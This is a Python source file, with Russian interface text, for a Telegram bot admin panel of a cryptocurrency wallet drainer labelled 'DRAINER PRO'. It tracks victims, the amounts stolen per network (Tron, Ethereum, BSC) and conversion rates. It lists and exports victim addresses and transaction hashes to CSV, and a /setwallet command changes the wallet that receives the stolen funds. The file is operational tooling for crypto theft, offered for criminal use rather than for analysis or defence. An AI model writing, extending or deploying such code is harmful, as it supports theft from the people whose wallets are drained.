# ═══════════════════════════════════════════════════════
# АДМИНКА ДРЕЙНЕРА — /drainer
# ═══════════════════════════════════════════════════════

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import CommandHandler, CallbackQueryHandler, ContextTypes
from telegram.constants import ParseMode
from database import db
from config import ADMIN_IDS, API_KEY

def is_admin(uid): return uid in ADMIN_IDS

async def drainer_admin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("❌ Нет доступа")
        return

    stats = db.get_drainer_stats()
    victims = db.get_drainer_victims(5)
    
    victims_text = ""
    for v in victims:
        addr = v['address'][:8] + '...' if v.get('address') else '?'
        victims_text += f"├ {addr} | {v.get('network','?')} | ${v.get('amount',0):,.2f}\n"

    text = f"""
<b>⚡ DRAINER PRO — ПАНЕЛЬ УПРАВЛЕНИЯ</b>

<b>📊 Статистика:</b>
├ Всего жертв: <b>{stats['total_victims']}</b>
├ Успешных сливов: <b>{stats['successful']}</b>
├ Всего добыто: <b>${stats['total_amount']:,.2f}</b>
├ Сегодня: <b>${stats['today_amount']:,.2f}</b>
└ Средний чек: <b>${stats['avg_amount']:,.2f}</b>

<b>📡 По сетям:</b>
├ Tron: <b>${stats['tron_amount']:,.2f}</b>
├ Ethereum: <b>${stats['eth_amount']:,.2f}</b>
└ BSC: <b>${stats['bsc_amount']:,.2f}</b>

<b>🕐 Последние сливы:</b>
{victims_text or '├ Нет данных'}
"""

    keyboard = InlineKeyboardMarkup([
        [InlineKeyboardButton("📊 Полная статистика", callback_data="dr_stats")],
        [InlineKeyboardButton("👥 Все жертвы", callback_data="dr_victims")],
        [InlineKeyboardButton("💰 Сменить кошелёк", callback_data="dr_wallet")],
        [InlineKeyboardButton("📥 Экспорт CSV", callback_data="dr_export")],
        [InlineKeyboardButton("🔔 Уведомления: ВКЛ", callback_data="dr_notify")],
        [InlineKeyboardButton("🔄 Обновить", callback_data="dr_refresh")],
    ])

    await update.message.reply_text(text, parse_mode=ParseMode.HTML, reply_markup=keyboard)

async def drainer_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id): return

    d = q.data

    if d == "dr_refresh":
        return await drainer_admin(update, context)

    elif d == "dr_stats":
        stats = db.get_drainer_stats()
        text = f"""
<b>📊 ПОЛНАЯ СТАТИСТИКА</b>

├ Жертв всего: <b>{stats['total_victims']}</b>
├ Успешно: <b>{stats['successful']}</b>
├ Пустых: <b>{stats['empty']}</b>
├ Ошибок: <b>{stats['errors']}</b>
├ Конверсия: <b>{stats['conversion']}%</b>
├ Общая сумма: <b>${stats['total_amount']:,.2f}</b>
├ Средний чек: <b>${stats['avg_amount']:,.2f}</b>
├ Сегодня жертв: <b>{stats['today_victims']}</b>
└ Сегодня сумма: <b>${stats['today_amount']:,.2f}</b>
"""
        await q.message.edit_text(text, parse_mode=ParseMode.HTML)

    elif d == "dr_victims":
        victims = db.get_drainer_victims(50)
        text = "<b>👥 ВСЕ ЖЕРТВЫ:</b>\n\n"
        for v in victims:
            addr = v['address'][:10] + '...' if v.get('address') else '?'
            text += f"├ <code>{addr}</code> | {v.get('network','?')} | ${v.get('amount',0):,.2f} | {v.get('date','')[:10]}\n"
        await q.message.edit_text(text, parse_mode=ParseMode.HTML)

    elif d == "dr_wallet":
        text = """
<b>💰 СМЕНА КОШЕЛЬКА</b>

Формат команды:
<code>/setwallet [сеть] [адрес]</code>

Примеры:
<code>/setwallet tron TXxx...</code>
<code>/setwallet ethereum 0xxx...</code>
<code>/setwallet bsc 0xxx...</code>
"""
        await q.message.edit_text(text, parse_mode=ParseMode.HTML)

    elif d == "dr_export":
        victims = db.get_drainer_victims(9999)
        csv_text = "date,address,network,amount,token,tx_hash\n"
        for v in victims:
            csv_text += f"{v.get('date','')},{v.get('address','')},{v.get('network','')},{v.get('amount',0)},{v.get('token','')},{v.get('tx_hash','')}\n"
        
        import os
        os.makedirs("data", exist_ok=True)
        path = "data/drainer_export.csv"
        with open(path, 'w', encoding='utf-8') as f:
            f.write(csv_text)
        
        await context.bot.send_document(q.from_user.id, open(path, 'rb'), filename="drainer_victims.csv")
        await q.answer("Файл отправлен!")

    elif d == "dr_notify":
        current = db.get_setting('drainer_notify', 'on')
        new = 'off' if current == 'on' else 'on'
        db.set_setting('drainer_notify', new)
        await q.answer(f"Уведомления: {new.upper()}")

async def set_wallet_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id): return
    args = context.args
    if len(args) < 2:
        await update.message.reply_text("❌ Формат: /setwallet tron TXxx...")
        return
    
    network, address = args[0], args[1]
    db.set_drainer_wallet(network, address)
    await update.message.reply_text(f"✅ Кошелёк <b>{network}</b> обновлён:\n<code>{address}</code>", parse_mode=ParseMode.HTML)

def register_drainer_admin(app):
    app.add_handler(CommandHandler("drainer", drainer_admin))
    app.add_handler(CommandHandler("setwallet", set_wallet_cmd))
    app.add_handler(CallbackQueryHandler(drainer_callback, pattern="^dr_"))